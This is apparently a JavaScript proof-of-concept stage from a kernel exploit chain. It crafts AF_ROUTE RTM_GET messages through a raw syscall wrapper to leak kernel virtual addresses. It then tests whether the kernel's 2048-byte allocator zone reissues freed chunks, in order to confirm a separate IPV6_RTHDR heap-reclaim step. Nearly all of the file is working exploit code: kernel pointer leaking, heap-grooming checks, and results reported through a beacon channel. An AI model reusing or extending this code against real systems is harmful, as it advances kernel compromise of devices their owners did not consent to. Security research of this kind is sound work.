// Reclaim control (negative test): two back-to-back RTM_GET leaks in ONE process with NOTHING
// allocated between them. If the 2048-zone chunk is deterministically reissued (malloc C, free C,
// malloc C again), VA2 should EQUAL VA1. That makes the VA2 != VA1 result in dce_f12reclaim.js
// attributable to the IPV6_RTHDR reclaim (not allocator noise). Expected: VA1 == VA2.
// DMAP_base this boot = 0xffffd89d00000000. Read-only. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const AF_ROUTE = 17, SOCK_RAW = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98, RTM_SEQ_MAGIC = 0x13371337, MSG_DONTWAIT = 0x80, SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_SETSOCKOPT = 0x69, SYS_SOCKET = 0x61, SYS_NANOSLEEP = 0xf0;
const DMAP_BASE = 0xffffd89d00000000n;
// SOL_SOCKET, AF_INET globals from core.js.

let st = null;

function build_rtm(msg) {
  const dst_off = RTM_HDR, genmask_off = dst_off + 0x10, author_off = genmask_off + 0x100;
  const msglen = author_off + 0x100 + 0x260; // 0x508 -> 2048 zone
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen);
  write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR);
  write32(msg + 0x14, RTM_SEQ_MAGIC);
  write8(msg + dst_off + 0x00, 0x10); write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f);
  write8(msg + genmask_off + 0x00, 0xff);
  write8(msg + author_off + 0x00, 0xff); write8(msg + author_off + 0x01, AF_INET6);
  return msglen;
}

function poc_run() {
  const backing = native_context.stage.backing;
  const msg = malloc(0x600);
  const msglen = build_rtm(msg);
  const reply1 = malloc(0x1000), reply2 = malloc(0x1000);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts + 0, 0n); write64(ts + 8, 10000000n);
  st = { r1_off: reply1 - backing, r2_off: reply2 - backing, cap: 0x1000 };

  const rsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]);
  const ropt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const w1 = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const nap1 = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd1 = poc_syscall(SYS_RECVFROM, [0, reply1, st.cap, MSG_DONTWAIT, 0, 0]);
  const w2 = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const nap2 = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd2 = poc_syscall(SYS_RECVFROM, [0, reply2, st.cap, MSG_DONTWAIT, 0, 0]);
  rsock.forward = [{ to: ropt, arg: 0 }, { to: w1, arg: 0 }, { to: rd1, arg: 0 }, { to: w2, arg: 0 }, { to: rd2, arg: 0 }];
  // slots: 0 getpid,1 rsock,2 ropt,3 w1,4 nap1,5 rd1,6 w2,7 nap2,8 rd2
  st.rd1 = 5; st.rd2 = 8;
  return [rsock, ropt, w1, nap1, rd1, w2, nap2, rd2];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function rbx_of(off, got) {
  const len = Math.min(got, st.cap);
  for (let i = RTM_HDR; i + 1 < len; i++) {
    if (stage_view.getUint8(off + i) === 0xff && stage_view.getUint8(off + i + 1) === 0x1c)
      return stage_view.getBigUint64(off + i + 0x88, true);
  }
  return null;
}

function poc_main() {
  if (!st) { beacon('F12C', 'state missing'); flush_beacons(); return; }
  const g1 = res32(st.rd1), g2 = res32(st.rd2);
  if (g1 <= 0 || g2 <= 0) { beacon('F12C', `VERDICT missing reply (recv1=${g1} recv2=${g2})`); flush_beacons(); return; }
  const va1 = rbx_of(st.r1_off, g1), va2 = rbx_of(st.r2_off, g2);
  if (va1 === null || va2 === null) { beacon('F12C', 'AUTHOR not found'); flush_beacons(); return; }
  beacon('F12C', `VA1=0x${va1.toString(16)} VA2=0x${va2.toString(16)} (no spray between)`);
  beacon('F12C', `VERDICT ${va1 === va2 ? 'VA1==VA2 as expected — deterministic reissue confirmed. The reclaim-test move (VA2!=VA1 WITH RTHDR) was caused by the RTHDR taking the freed chunk. Linchpin reclaim validated.' : `VA1 != VA2 even WITHOUT spray — the 2048 freelist is NOT simple LIFO; the reclaim test is inconclusive and reclaim needs explicit grooming.`}`);
  flush_beacons();
}
